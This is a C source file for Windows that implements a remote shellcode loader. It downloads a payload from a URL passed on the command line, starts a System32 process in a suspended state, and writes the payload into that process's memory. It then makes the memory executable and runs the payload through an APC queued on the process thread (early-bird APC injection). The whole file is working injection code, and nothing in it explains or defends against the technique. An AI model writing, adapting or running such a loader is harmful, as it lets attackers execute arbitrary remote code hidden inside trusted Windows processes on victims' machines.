#include <Windows.h>
#include <stdio.h>
#include <wininet.h>

#pragma comment(lib, "wininet.lib")
#pragma warning(disable:4996) // disable error to sprinft


BOOL downloadPayload(LPCSTR szUrl, PBYTE* pPayload, SIZE_T* sPayloadSize) {

	HINTERNET hInternet = NULL,
			  hFile = NULL;
	BOOL bSTATE = TRUE;

	SIZE_T sSize = NULL;
	DWORD bytesRead = 0;

	PBYTE pByte = NULL,
		pTmpBytes = NULL;

	// Create session
	hInternet = InternetOpenA(NULL, NULL, NULL, NULL, NULL);

	// Connection established
	hFile = InternetOpenUrlA(hInternet, szUrl, NULL, NULL, INTERNET_FLAG_HYPERLINK | INTERNET_FLAG_IGNORE_CERT_DATE_INVALID, NULL);

	// Allocate memory for Read File
	pTmpBytes = (PBYTE)LocalAlloc(LPTR, 1024);


	while (TRUE) {
		// Read File byte by byte
		if (!InternetReadFile(hFile, pTmpBytes, 1024, &bytesRead)) {
			printf("Error read bytes");
			return FALSE;
		}

		// Save bytes read.
		sSize += bytesRead;

		// First iteration allocate memory
		if (pByte == NULL)
			pByte = (PBYTE)LocalAlloc(LPTR, bytesRead);
		else
			// Second iteration expand memory.
			pByte = (PBYTE)LocalReAlloc(pByte, sSize, LMEM_MOVEABLE | LMEM_ZEROINIT);


		if (pByte == NULL) {
			bSTATE = FALSE; 
		}

		// Copy the chunk from pTmpBytes to the final buffer at the correct position
		memcpy((PVOID)(pByte + (sSize - bytesRead)), pTmpBytes, bytesRead);

		// Cleanup pTmpBytes.
		memset(pTmpBytes, '\0', bytesRead);

		// If fewer than 1024 bytes were read, end of file -> exit the loop
		if (bytesRead < 1024) {
			break;
		}
	}

	// Save payload
	*pPayload = pByte;
	*sPayloadSize = sSize;

	return bSTATE;
}


BOOL NewProcess(LPCSTR ProcessName, OUT HANDLE * hProcess, OUT DWORD* dwProcessId, OUT HANDLE* hThread) {

	char lpPath[MAX_PATH * 2];
	char windir[MAX_PATH];
	STARTUPINFOA Si = { 0 };
	PROCESS_INFORMATION Pi = { 0 };

	// Path "WINDIR"
	GetEnvironmentVariableA("WINDIR", windir, MAX_PATH);

	// Build the path
	sprintf(lpPath, "%s\\System32\\%s", windir, ProcessName);

	// Initialized STARTUPINFO
	Si.cb = sizeof(STARTUPINFO);

	// Create Process in SUSPENDED MODE
	if (!CreateProcessA(NULL, lpPath, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &Si, &Pi)) {
		printf("Error: %d \n", GetLastError());
		return FALSE;
	}

	// Save the process information
	*hProcess = Pi.hProcess;
	*dwProcessId = Pi.dwProcessId;
	*hThread = Pi.hThread;

	return TRUE;

}



BOOL Apcinjection(IN HANDLE hProcess, IN PBYTE pPayload, IN SIZE_T sPayload, IN HANDLE hThread) {

	DWORD oldprotect = 0;
	LPVOID memory = NULL;

	// Allocate memory in process
	memory = VirtualAllocEx(hProcess, NULL, sPayload, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

	// Write Payload in process memory
	WriteProcessMemory(hProcess, memory, pPayload, sPayload, NULL);

	// Change memory protect for execution.
	VirtualProtectEx(hProcess, memory, sPayload, PAGE_EXECUTE_READWRITE, &oldprotect);

	// Set the injection payload in the thread APC queue.
	QueueUserAPC((PAPCFUNC)memory, hThread, NULL);

	// Resume Thread
	ResumeThread(hThread);

	return TRUE;

}





int main(int agc, char * argv[]) {
	HANDLE hThread = NULL;
	HANDLE hProcess = NULL;
	DWORD dwProcessId = 0;
	PBYTE pPayload = NULL;
	SIZE_T sPayloadSize = NULL;


	NewProcess(argv[1], &hProcess, &dwProcessId, &hThread);

	Sleep(10000);

	downloadPayload(argv[2], &pPayload, &sPayloadSize);

	Apcinjection(hProcess, pPayload, sPayloadSize, hThread);
	
	WaitForSingleObject(hThread, INFINITE);

	CloseHandle(hProcess);
	CloseHandle(hThread);

	return 0;
}